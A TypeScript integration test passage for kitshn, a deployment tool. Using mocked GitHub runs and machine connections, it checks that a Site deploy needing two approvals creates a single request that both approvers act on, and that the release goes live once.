// A deploy to a Site that exists already, under a share that needs two approvals: both read one request, the start uses
// it up, and the release goes live once.
import { checkView } from "../src/v3/kernel/commit-checks.ts";
import type { EventEngine } from "../src/v3/kernel/pubsub.ts";
import { noSuchJob } from "../../daemon/src/v3/protocol.ts";
import { base64Of, concatBytes, sshString, utf8 } from "../../kitshn/src/ssh-agent.ts";
import {
  buildGraph,
  EACH_ASKS,
  isTerminal,
  approvalDecision,
  KERNEL_SETS,
  KITSHN_ROOM_ID,
  exportSessionJwk,
  jwkThumbprint,
  newSessionKey,
  notAsked,
  openUploads,
  proveSession,
  type JsonObject,
  type MemberId,
  type RequestView,
  type WireRequirement,
  execOps,
  type Verifier,
  CARD_OPERATIONS,
  OPERATION_LEVELS,
} from "@kitshn/core";
import { runInDurableObject } from "cloudflare:test";
import { env } from "cloudflare:workers";
import { SiteDO } from "../src/v3/site/do.ts";
import { RELEASE_CHANGED } from "@kitshn/core/publish";
import { afterEach, describe, expect, it, vi } from "vitest";
import { IDENTITY_SWITCH_KEY } from "../src/v3/db/identity-migration.ts";
import { changeIdentity, identitySnapshot } from "../src/v3/db/identity-store.ts";
import { migrateV3 } from "../src/v3/db/schema.ts";
import {
  addMemberEdge,
  putCard,
  putJob,
  putMember,
  putMeta,
  putPluginKv,
  putRoom,
  putWire,
} from "../src/v3/db/store.ts";
import { card } from "../src/v3/db/testkit.ts";
import { UnconfirmedJobRequest } from "../src/v3/kernel/exec.ts";
import { approvedFor } from "../src/v3/kernel/standing.ts";
import { olderConfigs } from "../src/v3/kernel/site-standing.ts";
import { opButtonOpProblem } from "@kitshn/core/active-site";
import { loadGraph } from "../src/v3/kernel/graph.ts";
import { PAUSE_MODE_KEY } from "../src/v3/kernel/op.ts";
import { ACTION_KINDS } from "../../kitshn/src/v3/recipe.ts";
import { endRestart, oweRestart, restartOf } from "../src/v3/kernel/run-restarts.ts";
import { recipeByRepoId, saveRecipe } from "../src/v3/kernel/recipes.ts";
import { readState } from "../src/v3/kernel/state.ts";
import { trackSql } from "../src/v3/db/cost.ts";
import { serviceStops } from "../src/v3/kernel/workload-placement.ts";
import { looksToEnd, openLooks } from "../src/v3/kernel/looks.ts";
import { runWebhook } from "../src/v3/kernel/schedules.ts";
import { externalFacts } from "../src/v3/kernel/external-projection.ts";
import { daemonTunnels } from "../src/v3/kernel/hosts.ts";
import { terminalPage } from "../src/v3/kernel/terminal-page.ts";
import { allOf, type Holds, lookEndsAt, revokedJobs, type RunsOn } from "../src/v3/kernel/passes.ts";
import { beginProjectionDrain, currentProjection } from "../src/v3/kernel/external-projection.ts";
import type { RuntimePolicy } from "../src/v3/identity/runtime.ts";
import type { WorkflowRun } from "../src/v3/plugins/github-app.ts";
import { CALLER_HEADER } from "../src/v3/kernel/router.ts";
import worker, { ProductionKitshnV3, type V3Env } from "../src/v3/worker.ts";
import { ConnectBridge, DAEMON_EXPOSURES_KIND } from "../src/v3/kernel/connect.ts";
import { exposureScopeKey } from "../src/v3/kernel/hosts.ts";
import { CARD_BUSY, V3_PROTOCOL } from "../../daemon/src/v3/protocol.ts";
import { PluginError } from "../src/v3/plugins/contract.ts";
import { githubPlugin } from "../src/v3/plugins/github.ts";
import { cfAppPlugin } from "../src/v3/plugins/cf-app.ts";
import { sqlCards } from "../src/v3/plugins/sql.ts";
import { FakeWorkers } from "../src/v3/plugins/workers.fixture.ts";
import { accessToken, stubAccessCerts } from "./access.ts";
import { Background } from "./background.ts";
import { manifestOf, sha256, type Files } from "./site.ts";

const settings = {
  ...(env as unknown as V3Env),
  KITSHN_HOST: "home.example.com",
  ACCESS_ADMIN_AUD: "admin",
  ACCESS_TEAM_DOMAIN: "team.example.com",
  ACCESS_PASSKEY_AUD: "step",
};
const origin = "https://" + settings.KITSHN_HOST;
const approval = (id: string) => ({ kind: "approval", memberId: id as MemberId, self: true }) as const;
const TWO = [approval("owner"), approval("jo")];
/** What the rows of a page say is new, and what it says once above them or beside them. */
const marksOf = ({ decision }: RequestView) => [
  ...(decision!.shared?.code ? [`All have new code: ${decision!.shared.code}`] : []),
  ...(decision!.things ?? []).flatMap(({ name, news }) => (news ? [`${name}: ${news}`] : [])),
  ...decision!.lines.flatMap(({ text }) => (text.startsWith("Removed: ") ? [text] : [])),
];
/** The lines of a plain list about what is new. */
const NEWS =
  / · (It is new|Changes |Only its code|Its approvals ended|The recipe changes nothing)|^Removed: /;
const FILES: Files = { "index.html": "one", "about.html": "who" };

type Answer = {
  ok: boolean;
  // oxlint-disable-next-line typescript/no-explicit-any
  data?: any;
  askId?: string;
  identityRequest?: true;
  error?: { code: string; message: string };
};

type Fixture = Awaited<ReturnType<typeof fixture>>;
async function fixture(state: DurableObjectState) {
  stubAccessCerts();
  vi.spyOn(console, "error").mockImplementation(() => {});
  let offset = 0;
  const clock = Date.now.bind(Date);
  vi.spyOn(Date, "now").mockImplementation(() => clock() + offset);
  migrateV3(state.storage, "activate-identity");
  const { sql } = state.storage;
  const background = new Background(state);
  beginProjectionDrain(sql, 0, true);
  putMeta(sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "on" }));
  for (const id of ["owner", "jo", "kim"])
    putMember(sql, { kind: "leaf", id, verifier: "person", externalId: id + "@example.com", body: {} });
  putMember(sql, { kind: "leaf", id: "bot", verifier: "token", externalId: "bot-client", body: {} });
  putMember(sql, {
    kind: "leaf",
    id: "shop",
    verifier: "repo",
    externalId: "acme/shop",
    body: { name: "acme/shop", repoId: "777" },
  });
  putRoom(sql, { id: "garden", name: "Garden", parentRoomId: null });
  putRoom(sql, { id: "shed", name: "Shed", parentRoomId: null });
  putCard(sql, card("box", { roomId: "shed", capabilities: { place: { name: "studio" } } }));
  const api = { workload: { driver: "cf-worker", script: "api", hostnames: [] } };
  putCard(sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: api }));
  const compose = { workload: { driver: "compose", hostname: "app.example.com" } };
  putCard(sql, card("app", { roomId: "garden", placeId: "box", capabilities: compose }));
  putCard(sql, card("site", { roomId: "garden", capabilities: { workload: { driver: "site" } } }));
  const full = { targetKind: "room", level: "control", ops: null, endsAt: null } as const;
  const plain = { ...full, asks: null, needsPasskey: false };
  putWire(sql, { ...plain, id: "admin", targetId: KITSHN_ROOM_ID, who: "owner" });
  putWire(sql, { ...plain, id: "jo", targetId: "garden", who: "jo" });
  /** `late`: kitshn knows only after it read the login settings that a passkey can count. */
  const flags = { enabled: true, passkeys: true, late: false };
  const runtime: RuntimePolicy = {
    enabled: () => flags.enabled,
    stage: () => undefined,
    sharing: { extendedWrites: () => true, changed: () => undefined },
    allowed: () => true,
    // A provider that is there for the first look at the shares, and gone for the request itself.
    providerLeaf: (_id, _row, { id }) => (id === "" ? ("shop" as MemberId) : null),
  };
  /** GitHub as kitshn meets it: the attempt of each run, whether it still goes on, and what kitshn started. */
  const github = {
    configured: true,
    onResolve: undefined as (() => void) | undefined,
    attempts: new Map<string, number>(),
    running: new Set<string>(),
    started: [] as string[],
  };
  const workers = new FakeWorkers();
  workers.live("api");
  /** The machines that are awake. */
  const awake = new Set<string>();
  /** The machines whose daemon does not check Compose files. */
  const unguarded = new Set<string>();
  /** The machine of the Sites: the version that it serves, the release of its Compose app, and what kitshn called. */
  const sites = {
    current: null as string | null,
    compose: null as string | null,
    calls: [] as string[],
    offline: false,
    inputs: [] as unknown[],
    plugins: null as object[] | null,
    protocol: V3_PROTOCOL as string,
    /** What the machine got from kitshn, and whether its calls fail. */
    sent: [] as unknown[],
    fails: false,
    /** The machine answers only after this. */
    wait: null as Promise<void> | null,
    /** The SSH keys that the machine offers. */
    keys: [] as object[],
    /** The bridge uses its own `call`, and the machine is gone. */
    real: false,
    gone: false,
  };
  class Integrated extends ProductionKitshnV3 {
    protected override accountApi() {
      return { accountId: "acct", call: workers.call };
    }
    protected override machineStatus(placeId: string) {
      const online = awake.has(placeId);
      return {
        online,
        version: null,
        os: null,
        ...(online ? { composeGuard: !unguarded.has(placeId) } : {}),
      };
    }
    /** Whether the machine of the app works on it. */
    private busy = false;
    protected override createPlugins(sql: SqlStorage) {
      const cloudflare = cfAppPlugin({
        accountId: "acct",
        api: workers,
        askKey: () => this.askKey(),
        cards: sqlCards(sql),
        onDeploy: (cardId, deployed) => this.deployCardUpdated(cardId, deployed),
        brought: (caller, events) => this.brought(caller, events),
        noteBrought: (request, events) => this.noteBrought(request, events),
        landStart: (job) => this.landWorker(job),
        nameOf: (member) => member,
      });
      const repoPlugin = githubPlugin({
        verify: { audiences: [origin], ownerIds: ["7"] },
        cards: sqlCards(sql),
        runs: { allow: () => {} },
        app: {
          resolveRepo: async (repo: string) => {
            github.onResolve?.();
            return { repo, repoId: "42", private: true, defaultBranch: "main" };
          },
        } as never,
        linkRepo: (id, data, who) => this.linkRepo(id, data, who),
        verifierOf: () => "token",
        recordChange: () => "change",
      });
      return [
        ...super.createPlugins(sql).filter(({ kind }) => kind !== "cf-app" && kind !== "github"),
        cloudflare,
        repoPlugin,
      ];
    }
    protected override deployBridge() {
      const bridge = super.deployBridge() as ConnectBridge;
      bridge.connected = () => !sites.offline;
      if (sites.plugins) {
        let attachment = {
          phase: "v3",
          placeId: "box",
          version: "dev",
          plugins: sites.plugins,
          protocol: sites.protocol,
        };
        const socket = {
          readyState: WebSocket.OPEN,
          deserializeAttachment: () => attachment,
          serializeAttachment: (next: typeof attachment) => (attachment = next),
          send: (text: string) => void sites.sent.push(JSON.parse(text)),
        };
        Object.assign(bridge, {
          socketOf: () => (sites.gone ? null : { socket, attachment }),
          report: () => ({
            protocol: "v3",
            connection: null,
            version: null,
            os: null,
            plugins: sites.plugins,
          }),
        });
      }
      bridge.sendJob = (_place, _id, { kind }) => {
        sites.calls.push(kind);
        return true;
      };
      bridge.call = async (_place, { op, input }) => {
        sites.calls.push(op);
        sites.inputs.push(input);
        if (sites.wait) await sites.wait;
        if (sites.fails) throw new PluginError("internal", "nft is missing");
        return { records: [] };
      };
      if (sites.real) {
        delete (bridge as Partial<ConnectBridge>).call;
        Object.assign(bridge, {
          request: async (_place: string, build: (id: string) => unknown) => {
            if (sites.gone) throw new PluginError("offline", "The machine box is not connected.");
            sites.sent.push(build("x"));
            return { open: true, door: true, seconds: 3600 };
          },
        });
      }
      bridge.machineCall = async (_place, _card, name, _member, input) => {
        sites.calls.push(name);
        if (name === "ssh-agent.identities") return { identities: sites.keys };
        if (name === "site.releases") return { staging: true, current: sites.current };
        if (name === "site.release_ready") return { ready: (input as { revision: string }).revision };
        if (name === "site.activate_release") return { ...(input as object), socket: "/site.sock" };
        if (name === "compose.retire_release") return { retired: (input as { release: string }).release };
        if (this.busy) throw new PluginError("internal", "box: invalid: an op on app " + CARD_BUSY);
        return { project: "app", release: sites.compose };
      };
      return bridge;
    }
    protected override startsWorkflows() {
      return github.configured;
    }
    protected override dispatchWorkflow(repoId: string, branch: string | null, allowed?: () => void) {
      // As the real one does: it looks up the installation first.
      github.onResolve?.();
      allowed?.();
      github.started.push(repoId);
      return Promise.resolve({
        repo: "acme/shop",
        branch: branch ?? "main",
        url: "https://github.com/acme/shop/actions",
      });
    }
    protected override workflowRun(_repoId: string, runId: string): WorkflowRun {
      const attempt = () => github.attempts.get(runId) ?? 1;
      return {
        read: async () => ({
          attempt: attempt(),
          ended: !github.running.has(runId),
          succeeded: false,
          conclusion: null,
        }),
        start: async () => {
          github.attempts.set(runId, attempt() + 1);
          github.started.push(runId);
          return true;
        },
        cancel: async () => {},
      };
    }
    /** The end of the connection that a machine talks to. */
    machine() {
      return this.deployBridge() as unknown as {
        sessions: { redeem(placeId: string, message: object, protocol: string): Promise<{ ok: boolean }> };
        jobReport(placeId: string, message: object): void;
        jobResult(attachment: object, message: object): void;
      };
    }
    works(on: boolean) {
      this.busy = on;
    }
    protected override identityActivation() {
      return {
        installation: "home",
        passkeyPolicyPossible: () => flags.passkeys,
        passkeyPolicyConfirmed: () => true,
        preparePolicy: async () => {
          if (flags.late) flags.passkeys = true;
        },
        runtime,
      };
    }
  }
  let map = new Integrated(state, settings);
  const bindings = { ...settings, KITSHN: { getByName: () => map } as unknown as V3Env["KITSHN"] };
  const post = async (who: string, path: string, body: BodyInit, headers: Record<string, string> = {}) =>
    worker.fetch(
      new Request(origin + path, {
        method: "POST",
        body,
        headers: {
          "content-type": "application/json",
          "cf-access-jwt-assertion": await accessToken(
            "admin",
            who === "bot" ? { common_name: "bot-client" } : { email: who + "@example.com" },
            {
              issuedAt: Math.floor(Date.now() / 1000),
              expiresAt: Math.floor(Date.now() / 1000) + 300,
            },
          ),
          // The CLI makes a new one for each call.
          "x-kitshn-request-id": crypto.randomUUID(),
          ...headers,
        },
      }),
      bindings,
    );
  const op = async (who: string, name: string, input: unknown, body?: string) =>
    (
      await post(
        who,
        "/op/" + name,
        body ?? JSON.stringify(input),
        body === undefined
          ? {}
          : { "x-kitshn-input": JSON.stringify(input), "content-length": String(body.length) },
      )
    ).json<Answer>();
  /** A person with a login of their own, as `kitshn` calls for them. `parent`: the request that they waited for. */
  const own = async (
    who: string,
    name: string,
    input: unknown,
    more: { body?: string; parent?: string; noAsk?: boolean } = {},
  ) => {
    await identity(who, "inbox", {});
    const response = await post(who, "/op/" + name, more.body ?? JSON.stringify(input), {
      ...logins.get(who),
      "Kitshn-Identity": "1",
      ...(more.noAsk ? { "X-Kitshn-No-Ask": "1" } : {}),
      ...(more.parent ? { "x-kitshn-request-parent": more.parent } : {}),
      ...(more.body === undefined
        ? {}
        : { "x-kitshn-input": JSON.stringify(input), "content-length": String(more.body.length) }),
    });
    return { status: response.status, ...(await response.json<Answer>()) };
  };
  const share = (requirements: readonly WireRequirement[], more: object = {}) =>
    changeIdentity(
      state.storage,
      {
        revision: identitySnapshot(sql).revision,
        wires: [{ ...full, id: "share", targetId: "garden", who: "bot", ...more, requirements }],
      },
      { extendedWrites: true, supported: () => true, authorize: () => true },
    );
  share(TWO);
  const shareAll = (wires: readonly { id: string; targetId: string; [more: string]: unknown }[]) =>
    changeIdentity(
      state.storage,
      {
        revision: identitySnapshot(sql).revision,
        wires: wires.map((wire) => ({ ...full, who: "bot", ...wire }) as never),
      },
      { extendedWrites: true, supported: () => true, authorize: () => true },
    );
  const trust = (providers: readonly object[]) =>
    changeIdentity(
      state.storage,
      {
        revision: identitySnapshot(sql).revision,
        trust: { defaultAgeMs: 600_000, providers: providers as never },
      },
      { extendedWrites: true, supported: () => true, authorize: () => true },
    );
  const logins = new Map<string, Record<string, string>>();
  async function identity<T>(who: string, path: string, body: unknown) {
    if (!logins.has(who)) {
      const login = await post(who, "/api/identity/capabilities", JSON.stringify({ version: 1 }));
      logins.set(who, { "Kitshn-Login": (await login.json<{ handle: string }>()).handle });
    }
    const response = await post(who, "/api/identity/" + path, JSON.stringify(body), logins.get(who));
    return response.json<T>();
  }
  const view = async (who: string, id: string) =>
    (await identity<{ requests: RequestView[] }>(who, "inbox", { opened: id })).requests.find(
      (each) => each.id === id,
    );
  async function approve(who: string, id: string | undefined) {
    const seen = (await view(who, id!))!;
    const row = seen.rows.find((each) => each.actions.includes("approve"))!;
    const response = { requestId: id, rowId: row.id, nonce: row.nonce, action: "approve" };
    return identity(who, "respond", { response });
  }
  const manifest = (files = FILES) => manifestOf(files, { hostnames: [] });
  const deploy = async (files = FILES, requestId?: string, who = "bot") =>
    op(who, "release.deploy", {
      cardId: "site",
      manifest: await manifest(files),
      ...(requestId === undefined ? {} : { requestId }),
    });
  const upload = async (revision: string, files = FILES, who = "bot") => {
    const answers: Answer[] = [];
    for (const [path, text] of Object.entries(files))
      answers.push(await op(who, "release.upload", { cardId: "site", revision, path }, text));
    return answers;
  };
  const activate = async (revision: string, files = FILES, who = "bot") =>
    op(who, "release.activate", { cardId: "site", revision, manifest: await manifest(files) });
  /** The steps of a release to any card, on the edge or on the machine. */
  const releaseOf = (cardId: string, more: object, files = FILES) => {
    const input = async () => ({ cardId, manifest: await manifestOf(files, { hostnames: [], ...more }) });
    return {
      deploy: async () => op("bot", "release.deploy", await input()),
      bundle: async (revision: string) =>
        op("bot", "release.bundle", { ...(await input()), revision, key: thumbprint }),
      upload: async (revision: string) => {
        for (const [path, text] of Object.entries(files))
          expect(await op("bot", "release.upload", { cardId, revision, path }, text)).toMatchObject({
            ok: true,
          });
      },
      activate: async (revision: string) => op("bot", "release.activate", { ...(await input()), revision }),
      /** kitshn sees that the address answers with the new version. */
      route: () =>
        sql.exec("UPDATE site_releases SET routed_at=? WHERE card_id=? AND current=1", Date.now(), cardId),
    };
  };
  const workerPlan = async (files = FILES, more: object = {}) => ({
    cardId: "api",
    module: "export default {}",
    assets: {
      files: (await manifest(files)).files.map(({ path, sha256 }) => ({
        path: "/" + path,
        sha256,
        size: files[path]!.length,
      })),
    },
    ...more,
  });
  const deployWorker = async (files = FILES, more: object = {}, who = "bot") =>
    op(who, "cf-app.deploy", await workerPlan(files, more));
  const uploadWorker = async (groups: readonly string[][], files = FILES, who = "bot") => {
    const { assets } = await workerPlan(files);
    for (const group of groups) {
      const parts = group.map((path) => {
        const { sha256, size } = assets.files.find((file) => file.path === path)!;
        return (
          JSON.stringify({ sha256, size, type: "text/html; charset=utf-8" }) + "\n" + files[path.slice(1)]!
        );
      });
      expect(await op(who, "cf-app.assets_upload", { cardId: "api" }, parts.join(""))).toMatchObject({
        ok: true,
      });
    }
  };
  const session = await newSessionKey();
  const thumbprint = await jwkThumbprint(await exportSessionJwk(session.publicKey));
  const deployApp = async (digest = "a", bundle: object = {}, more: object = {}) =>
    op("bot", "deploy.start", {
      cardId: "app",
      key: thumbprint,
      hostnames: ["app.example.com"],
      bundle: {
        file: "compose.yaml",
        port: null,
        environment: "production",
        recipeKey: "app",
        dump: null,
        files: { count: 1, digest: digest.repeat(64) },
        envNames: ["TOKEN"],
        ...bundle,
      },
      ...more,
    });
  /** What the machine of the app sends: the Session of a Pass opens, and the Job starts or ends. */
  let machine = map.machine();
  const opens = async (grant: { pass: string; jobId: string }, protocol: string = V3_PROTOCOL) => {
    const nonce = crypto.randomUUID();
    const proof = await proveSession(session, {
      passId: grant.pass,
      jobId: grant.jobId,
      placeId: "box",
      nonce,
    });
    return machine.sessions.redeem("box", { passId: grant.pass, nonce, proof }, protocol);
  };
  /** The machine connects with a daemon that started anew. */
  const boots = (id: string) =>
    (machine as unknown as { booted(place: string, boot: string): void }).booted("box", id);
  const report = (jobId: string, event: { kind: string; [more: string]: unknown }) => {
    map.works(event.kind === "start");
    machine.jobReport("box", { type: "job-report", jobId, event });
  };
  const readsOf = (work: () => void) => {
    const { storage } = (map as unknown as { ctx: { storage: DurableObjectStorage } }).ctx;
    const plainSql = Object.getOwnPropertyDescriptor(storage, "sql");
    const { sql: value, cost } = trackSql(storage.sql);
    Object.defineProperty(storage, "sql", { value, configurable: true, enumerable: true });
    try {
      work();
    } finally {
      if (plainSql) Object.defineProperty(storage, "sql", plainSql);
      else Reflect.deleteProperty(storage, "sql");
    }
    return cost().rowsRead;
  };
  const events = () => (map as unknown as { events(): EventEngine }).events();
  /** A workflow run of acme/shop deploys, or makes another call. */
  const run = async (runId: string, files = FILES, other?: { name: string; input: object }) => {
    const caller = {
      verifier: "repo",
      externalId: "acme/shop",
      preview: false,
      passkey: false,
      oidcRepoId: "777",
      oidcRunId: runId,
      oidcRunAttempt: String(github.attempts.get(runId) ?? 1),
      oidcEvent: "push",
      oidcRef: "refs/heads/main",
      oidcActor: "owner",
      oidcOwner: "acme",
    };
    const response = await map.fetch(
      new Request(origin + "/op/" + (other?.name ?? "release.deploy"), {
        method: "POST",
        headers: {
          "content-type": "application/json",
          [CALLER_HEADER]: JSON.stringify(caller),
          "x-kitshn-request-id": crypto.randomUUID(),
        },
        body: JSON.stringify(
          other?.input ?? { cardId: "site", requestId: "github-" + runId, manifest: await manifest(files) },
        ),
      }),
    );
    return response.json<Answer>();
  };
  /** A caller as the edge proved it, or one that kitshn makes itself, such as a button of a Site. */
  const as = async (caller: object, name: string, input: unknown): Promise<Answer> => {
    if ("memberId" in caller) {
      const kernel = map as unknown as {
        runOperation(...call: unknown[]): Promise<{ result: Answer }>;
      };
      const ask = { intent: null, requestedDuration: "once", labels: null, noAsk: false };
      return (
        await kernel.runOperation(
          { passkey: false, preview: false, plugin: null, ask, ...caller },
          name,
          input,
          null,
        )
      ).result;
    }
    const response = await map.fetch(
      new Request(origin + "/op/" + name, {
        method: "POST",
        headers: {
          "content-type": "application/json",
          [CALLER_HEADER]: JSON.stringify({ preview: false, passkey: false, ...caller }),
          "x-kitshn-request-id": crypto.randomUUID(),
        },
        body: JSON.stringify(input),
      }),
    );
    return response.json<Answer>();
  };
  return {
    as,
    sql,
    flags,
    workers,
    sites,
    storage: state.storage,
    newLogin: (who: string) => logins.delete(who),
    failNextCertificate: () =>
      vi
        .spyOn(map as unknown as { sshCa(): Promise<unknown> }, "sshCa")
        .mockRejectedValueOnce(new Error("signer unavailable")),
    sessionHolds: (on: string | RunsOn, at: number) =>
      (machine.sessions as unknown as { holds: Holds }).holds(typeof on === "string" ? allOf(on) : on, at),
    awake,
    unguarded,
    shareAll,
    trust,
    identity,
    releaseOf,
    deployApp,
    thumbprint,
    opens,
    report,
    boots,
    finishBackup: (id: string, ok: boolean) =>
      machine.jobResult(
        { placeId: "box" },
        { type: "jobResult", id: Number(id), result: { ok, output: "done" } },
      ),
    workerPlan,
    deployWorker,
    uploadWorker,
    github,
    run,
    /** The alarm runs, and kitshn is done with each run that is due. */
    settle: async () => {
      await map.alarm();
      await expect
        .poll(() => sql.exec("SELECT 1 FROM run_restarts WHERE due<=?", Date.now()).toArray().length)
        .toBe(0);
    },
    share,
    post,
    own,
    unshare: () =>
      changeIdentity(
        state.storage,
        { revision: identitySnapshot(sql).revision, wires: [{ id: "share", delete: true }] },
        { extendedWrites: true, supported: () => true, authorize: () => true },
      ),
    shareWith: (who: string, more: object = {}) =>
      putWire(sql, {
        ...plain,
        id: "to-" + who,
        targetKind: "card",
        targetId: "site",
        who,
        level: "use",
        ...more,
      }),
    /** An ordinary share of a Room for one person. */
    grant: (targetId: string, who: string, more: object = {}) =>
      putWire(sql, { ...plain, id: `${targetId}-${who}`, targetId, who, ...more }),
    /** kitshn restarts, and a message of the machine wakes it. */
    restart: () => {
      map = new Integrated(state, settings);
      machine = map.machine();
    },
    /** kim owns kitshn instead of the owner. */
    dropOwner: () => putWire(sql, { ...plain, id: "admin", targetId: KITSHN_ROOM_ID, who: "kim" }),
    cameOnline: (placeId: string) =>
      (map as unknown as { machineCameOnline(placeId: string): void }).machineCameOnline(placeId),
    /** What every change of the map does. */
    /** The grants go to the machine, as they do after each change. */
    push: () => {
      const bridge = (map as unknown as { bridge(): never }).bridge() as {
        socketOf(place: string): { socket: unknown };
        pushTo(socket: unknown, graph: unknown, now: number): Promise<void>;
      };
      return bridge.pushTo(bridge.socketOf("box").socket, externalFacts(sql), Date.now());
    },
    /** Counts how often kitshn plans to repair Cloudflare, because other addresses are open. */
    repairs: () => vi.spyOn(map as unknown as { exposuresChanged(): Promise<void> }, "exposuresChanged"),
    /** The machine says what its plugin exposes. */
    reports: (plugin: string, exposures: readonly object[]) => {
      const bridge = (map as unknown as { bridge(): never }).bridge() as {
        socketOf(place: string): { socket: unknown; attachment: unknown };
        exposures(...of: unknown[]): void;
      };
      const { socket, attachment } = bridge.socketOf("box");
      bridge.exposures(socket, attachment, exposures, loadGraph(sql), plugin);
    },
    /** What opens a port in the bridge. */
    doorSessions: () =>
      (
        map as unknown as { deployBridge(): { sessions: { opens: (...a: unknown[]) => number } } }
      ).deployBridge().sessions,
    doorCall: (message: object) =>
      (map as unknown as { deployBridge(): ConnectBridge })
        .deployBridge()
        .call("box" as never, message as never),
    /** The alarm finds each Action whose time has come, and somebody calls the address of a webhook. */
    ticks: () => map.runActionSchedules(Date.now()),
    hook: (cardId: string, action: string) =>
      runWebhook(
        (map as unknown as { scheduleDeps(): Parameters<typeof runWebhook>[0] }).scheduleDeps(),
        cardId as never,
        action,
        Date.now(),
      ),
    changed: () => map.publish([{ event: { type: "graph.changed", changeId: null }, to: "all" }]),
    /** The rows that kitshn reads after a change, to find what nobody stands by any more. */
    readsToEnd: () => readsOf(() => void (map as unknown as { endLooks(): boolean }).endLooks()),
    readsOf,
    events,
    /** What the pages of a Site and its queue ask kitshn at each call. */
    site: () => map,
    /** The rows of one call. What earlier calls left running, such as the copy of the public pages, ends first. */
    costOf: async (work: () => unknown) => {
      await background.done();
      const { storage } = (map as unknown as { ctx: { storage: DurableObjectStorage } }).ctx;
      const plainSql = Object.getOwnPropertyDescriptor(storage, "sql");
      const { sql: value, cost } = trackSql(storage.sql);
      Object.defineProperty(storage, "sql", { value, configurable: true, enumerable: true });
      try {
        await work();
      } finally {
        if (plainSql) Object.defineProperty(storage, "sql", plainSql);
        else Reflect.deleteProperty(storage, "sql");
      }
      return cost();
    },
    /** Whether the people of a request still stand by it, as kitshn asks right before a start. */
    holds: (id: string, at: number) =>
      (
        map as unknown as {
          deployRequests(any: "any"): { holds: Holds } | null;
        }
      )
        .deployRequests("any")
        ?.holds(allOf(id), at) === true,
    /** kitshn hears an event, and a machine works on one. */
    hears: (event: object) => {
      const all = { v: 1, time: Date.now(), seq: 0, causationId: null, depth: 0, source: "test", ...event };
      return events().publish(loadGraph(sql), all as never, Date.now(), () => !sites.gone);
    },
    pause: (on: boolean) => putMeta(sql, PAUSE_MODE_KEY, on ? "pause" : "off"),
    op,
    view,
    approve,
    deploy,
    upload,
    activate,
    /** Asks, and everybody approves at the same moment. */
    approved: async (files = FILES, requestId?: string) => {
      const { askId, identityRequest } = await deploy(files, requestId);
      if (identityRequest) await Promise.all(["owner", "jo"].map((who) => approve(who, askId)));
      else
        expect(
          await op("owner", "ask.answer", {
            askId,
            answer: "approve",
            duration: "once",
            targetScope: "card",
            opScope: "op",
          }),
        ).toMatchObject({ ok: true });
      return askId!;
    },
    /** What the page of one person says. */
    asks: () =>
      sql
        .exec<{ id: string; spec: string }>("SELECT id, spec FROM asks")
        .toArray()
        .map(({ id, spec }) => ({ id, ...(JSON.parse(spec) as { effects: string[]; kinds: string[] }) })),
    rows: () => sql.exec("SELECT revision FROM site_releases WHERE caller='bot'").toArray().length,
    live: () =>
      sql.exec("SELECT revision FROM site_heads WHERE card_id='site'").toArray()[0]?.["revision"] ?? null,
    requests: () =>
      sql
        .exec("SELECT closed FROM request_parents")
        .toArray()
        .map((row) => row["closed"]),
    /** What the alarm deletes of requests that are over. */
    sweeps: () => {
      type Requests = { nextDue(): number | null; sweep(): unknown };
      const { requests } = (
        map as unknown as { identityRuntime(): { requests: Requests } }
      ).identityRuntime();
      const due = requests.nextDue();
      if (due === null || due > Date.now()) return;
      requests.sweep();
      // Else the alarm would come again at once, for ever.
      expect(requests.nextDue() ?? Infinity).toBeGreaterThan(Date.now());
    },
    advance: (ms: number) => {
      offset += ms;
    },
  };
}
afterEach(() => vi.restoreAllMocks());
// Only the alarm of the object under test runs, when the test asks for it. The one behind it wakes for the alarm that it
// left, also when its test is over, and a thousand of those slow down the tests that still run.
const { alarm } = ProductionKitshnV3.prototype;
ProductionKitshnV3.prototype.alarm = async function (this: ProductionKitshnV3) {
  if (this.constructor !== ProductionKitshnV3) await alarm.call(this);
};
const scenario = (name: string, test: (f: Fixture) => Promise<void>) =>
  it(name, () =>
    runInDurableObject(settings.KITSHN.getByName(crypto.randomUUID()), async (_object, state) =>
      test(await fixture(state)),
    ),
  );

scenario("both approvers read one request, and the deploy goes live once", async (f) => {
  const asked = await f.deploy();
  expect(asked).toMatchObject({ ok: false, identityRequest: true, askId: expect.any(String) });
  // The same call finds the same request.
  expect((await f.deploy()).askId).toBe(asked.askId);
  const status = async () => (await f.op("bot", "ask.read", { askId: asked.askId })).data;
  const decides = async () => approvalDecision(await status(), asked.askId!, "release.deploy");
  expect(await status()).toMatchObject({ state: "pending", nextAction: { kind: "wait" } });
  expect((await f.op("kim", "ask.read", { askId: asked.askId })).error?.code).toBe("not-found");
  await f.approve("owner", asked.askId);
  expect(await decides()).toBe("pending");
  // As on an ordinary request, the lines are for the approvers. The caller reads its own words.
  expect(await status()).toMatchObject({ text: expect.stringContaining("site"), effects: [] });
  expect((await f.op("jo", "ask.read", { askId: asked.askId })).data.effects.join()).toContain("about.html");
  expect((await f.deploy()).askId).toBe(asked.askId);
  const seen = await f.view("jo", asked.askId!);
  expect(seen).toMatchObject({ op: "release.deploy", state: "pending" });
  expect(seen!.effects.join("\n")).toContain("about.html");
  await f.approve("jo", asked.askId);
  expect(await decides()).toBe("retryExact");
  const started = await f.deploy();
  expect(await decides()).toBe("verify");
  expect(started).toMatchObject({ ok: true, data: { state: "staging" } });
  const { revision } = started.data;
  expect(f.requests()).toEqual(["consumed"]);
  // A lost reply: the same call goes on.
  expect((await f.deploy()).data.revision).toBe(revision);
  expect((await f.upload(revision)).every(({ ok }) => ok)).toBe(true);
  expect(await f.activate(revision)).toMatchObject({ ok: true, data: { state: "confirmed" } });
  expect(f.live()).toBe(revision);
  expect((await f.deploy()).data.revision).toBe(revision);
  expect(f.requests()).toEqual(["consumed"]);
  // Other files are another request.
  expect(await f.deploy({ "index.html": "two" })).toMatchObject({ ok: false, identityRequest: true });
});

const HOUR = 60 * 60 * 1000;
const DAY = 24 * HOUR;
const CHANGED = { ok: false, error: { code: "refused", message: RELEASE_CHANGED } };
const asks = { ok: false, askId: expect.any(String) };

// The table "What happens after an interruption" of #728, for a Site that kitshn hosts.
describe.each([
  ["one approval", [approval("owner")]],
  ["two approvals", TWO],
] as const)("a deploy on %s that stops", (_, requirements) => {
  const stops = (name: string, test: (f: Fixture) => Promise<void>) =>
    scenario(name, async (f) => {
      f.share(requirements);
      await test(f);
    });

